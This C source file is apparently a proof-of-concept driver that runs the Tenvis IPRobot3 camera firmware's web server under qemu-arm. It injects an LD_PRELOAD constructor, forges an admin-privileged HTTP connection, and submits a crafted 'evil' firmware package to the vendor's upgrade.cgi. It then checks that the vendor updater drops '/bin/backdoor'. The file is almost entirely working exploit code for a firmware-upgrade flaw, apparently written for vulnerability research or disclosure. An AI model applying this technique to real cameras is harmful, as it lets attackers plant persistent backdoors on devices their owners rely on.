/* B10-05 Tenvis IPRobot3 - qemu-user driver (ARMv5TE soft-float, built as an LD_PRELOAD'd
 * shared object whose constructor runs after libc's init and before the vendor entry point).
 *
 * It builds an HTTP connection descriptor exactly as the vendor web server fills it
 * (offsets taken from ipc_server's upload handler @0x251bc and HI_CGI_Interface @0x115e0),
 * feeds the multipart body to the vendor code through a real socket, and calls the
 * vendor's own CGI entry point.  Nothing in ipc_server is patched.
 *
 *   env POC_MODE   0 = admin session (privilege 15) + forged package with the fixed trailer -> accepted
 *                  1 = user session (privilege 3)                                             -> 403
 *                  2 = admin + trailer with a wrong flag word                                 -> rejected
 *                  3 = admin + well-formed trailer of type 0x1001 (restore)                       -> rejected
 *        POC_BODY   file holding the multipart body
 *        POC_PRE    number of leading body bytes already buffered in conn->data
 */
typedef unsigned int u32;
typedef unsigned char u8;
typedef unsigned long ulong;

extern int printf(const char *, ...);
extern int puts(const char *);
extern int fflush(void *);
extern int setvbuf(void *, char *, int, unsigned int);
extern void *stdout;
extern char *getenv(const char *);
extern int atoi(const char *);
extern int open(const char *, int, ...);
extern int read(int, void *, u32);
extern long write(int, const void *, ulong);
extern int close(int);
extern unsigned int sleep(unsigned int);
extern int socketpair(int, int, int, int *);
extern void exit(int) __attribute__((noreturn));

static long slen(const char *s) { long n = 0; while (s[n]) n++; return n; }
static void out(const char *s) { if (write(2, s, slen(s)) < 0) exit(9); }
static void outnum(long v)
{
    char b[24]; int i = 23, neg = v < 0;
    unsigned long u = neg ? (unsigned long)(-(v + 1)) + 1 : (unsigned long)v;
    b[i] = 0;
    if (!u) b[--i] = '0';
    while (u) { b[--i] = '0' + u % 10; u /= 10; }
    if (neg) b[--i] = '-';
    out(b + i);
}

#define HI_CGI_INTERFACE ((int (*)(void *, const char *))0x115e0)   /* url -> do_upgrade / do_restore / param.cgi */
#define INIT_ARRAY ((u32 *)0x2e64e4)                                /* the ELF's own DT_INIT_ARRAY (run before our call) */
#define CFG_TABLE_ENTRY6 ((u32 *)0xa0a94)                            /* [sysinfo] entry of the run-time config table */
#define SYSINFO_SIZE 0x190
#define SOFTVER_OFF 0xf0

static u8 conn[0x400] __attribute__((aligned(8)));
static u8 data[0x2000] __attribute__((aligned(8)));
static char sysinfo[SYSINFO_SIZE] __attribute__((aligned(8)));
static char str_post[] = "POST";
static char str_url[] = "/cgi-bin/hi3510/upgrade.cgi";
static char str_query[] = "-filename=evil_V1.2.1.0.0.pkg";
static char str_ctype[] = "Content-Type";
static char str_ctypev[] = "multipart/form-data; boundary=----PoCBoundary";
static char str_clen[] = "Content-Length";
static char clen_str[16];

static char *put10(char *p, int v)      /* decimal text, returns pointer to the first digit */
{
    int i = 15; p[i] = 0;
    if (!v) p[--i] = '0';
    while (v && i) { p[--i] = '0' + v % 10; v /= 10; }
    return p + i;
}

__attribute__((constructor)) static void drv(void)
{
    int mode = atoi(getenv("POC_MODE"));
    const char *body_path = getenv("POC_BODY");
    int pre = atoi(getenv("POC_PRE"));
    const int hdr_len = 0x100;
    int sv[2], fd, n = 0, rc, i;

    setvbuf(stdout, 0, 2 /*_IONBF*/, 0);   /* vendor printf() visible even when stdout is a pipe */
    out("[drv] vendor ipc_server runs unmodified under qemu-arm; POC_MODE=");
    outnum(mode); out("\n");

    /* the executable's own initialiser (normally run by the loader before main) */
    if (*INIT_ARRAY) { ((void (*)(void))*INIT_ARRAY)(); }

    /* Boot-time state: on the device the init code copies [sysinfo] of
     * conf/config_sysinfo.ini (softver = "V1.0.0.1") into the config table entry; the
     * standalone process has not run that init, so seed the same value here. */
    for (i = 0; i < SYSINFO_SIZE; i++) sysinfo[i] = 0;
    CFG_TABLE_ENTRY6[0x108 / 4] = (u32)sysinfo;
    CFG_TABLE_ENTRY6[0x10c / 4] = 1;

    for (i = 0; i < (int)sizeof(conn); i++) conn[i] = 0;
    for (i = 0; i < (int)sizeof(data); i++) data[i] = 0;

    fd = open(body_path, 0);
    if (fd < 0) { out("[drv] cannot open body\n"); exit(3); }
    while ((rc = read(fd, data + hdr_len + n, 0x1000)) > 0) n += rc;
    close(fd);
    if (n <= pre || n - pre > 0x300) { out("[drv] body length out of range: "); outnum(n); out("\n"); exit(3); }

    /* the first `pre` body bytes are what the HTTP layer had already received together with
     * the request head; the rest is still in the socket. */
    if (socketpair(1 /*AF_UNIX*/, 1 /*SOCK_STREAM*/, 0, sv) < 0) { out("[drv] socketpair failed\n"); exit(3); }
    {
        long w = 0;
        while (w < n - pre) {
            long k = write(sv[0], data + hdr_len + pre + w, n - pre - w);
            if (k <= 0) { out("[drv] short write\n"); exit(3); }
            w += k;
        }
    }
    char *clenp = put10(clen_str, n);

#define W(off, val) (*(volatile u32 *)(conn + (off)) = (u32)(val))
    W(0x08, str_post);                 /* method */
    W(0x0c, str_url);                  /* url */
    W(0x14, str_query);                /* query string */
    W(0x30, 2);                        /* header count */
    W(0x34, hdr_len);                  /* len_headers */
    W(0x38, str_ctype);                /* header[0].name */
    W(0x3c, str_ctypev);               /* header[0].value */
    W(0x40, str_clen);                 /* header[1].name */
    W(0x44, clenp);                    /* header[1].value */
    W(0x244, sv[1]);                   /* client socket */
    W(0x298, data);                    /* conn->data */
    W(0x2a4, hdr_len + pre);           /* conn->data_len */
    W(0x2a8, mode == 1 ? 3 : 15);      /* privilege level: 15 = admin (config_user.ini authtype) */

    {   /* what the vendor's own [sysinfo] loader (callback @0x2b578 of config entry 6) reads from the
         * shipped conf/config_sysinfo.ini: show the string fields of the 0x190-byte struct */
        static char sb[0x190];
        int k, r2 = ((int (*)(int, int, void *))0x2b578)(0, 0, sb);
        out("[drv] vendor sysinfo loader(0,0,buf) -> "); outnum(r2);
        out("; string fields at +0x00/+0xa0/+0xf0: '");
        for (k = 0; k < 0x64 && sb[k]; k++) if (write(2, sb + k, 1) < 0) exit(9);
        out("' '");
        for (k = 0xa0; k < 0x104 && sb[k]; k++) if (write(2, sb + k, 1) < 0) exit(9);
        out("' '");
        for (k = 0xf0; k < 0x154 && sb[k]; k++) if (write(2, sb + k, 1) < 0) exit(9);
        out("'\n");
    }
    out("[drv] request: POST /cgi-bin/hi3510/upgrade.cgi, Content-Length=");
    outnum(n); out(", session privilege (conn+0x2a8)="); outnum(mode == 1 ? 3 : 15); out("\n");
    out("[drv] ---- vendor ipc_server output ----\n");
    rc = HI_CGI_INTERFACE(conn, str_url);
    close(sv[1]);                       /* peer closed: the read loop below ends at EOF */
    out("[drv] ---- HI_CGI_Interface returned ");
    outnum((int)rc); out(" ----\n[drv] HTTP response written by the vendor code to the client socket:\n");
    {
        char buf[2048];
        int got, k;
        for (k = 0; k < 8; k++) {
            got = read(sv[0], buf, sizeof(buf));
            if (got <= 0) break;
            if (write(2, buf, got) < 0) exit(9);
        }
    }
    /* The vendor apply step runs in a worker thread (upgrade_proc @0x247b0 -> updater ELF).  Under
     * qemu-user pthread_join() in do_upgrade returns at once, so wait here until the updater has
     * unpacked the package and finished its chmod / sync tail. */
    {
        int k, fd2;
        for (k = 0; k < 240; k++) {
            fd2 = open("/bin/backdoor", 0);
            if (fd2 >= 0) { close(fd2); break; }
            sleep(1);
        }
        out("[drv] worker thread: /bin/backdoor ");
        out(k < 240 ? "dropped by the vendor updater after " : "NOT present after ");
        outnum(k); out(" s\n");
        sleep(14);
    }
    out("[drv] end\n");
    fflush(0);
    exit(0);
}
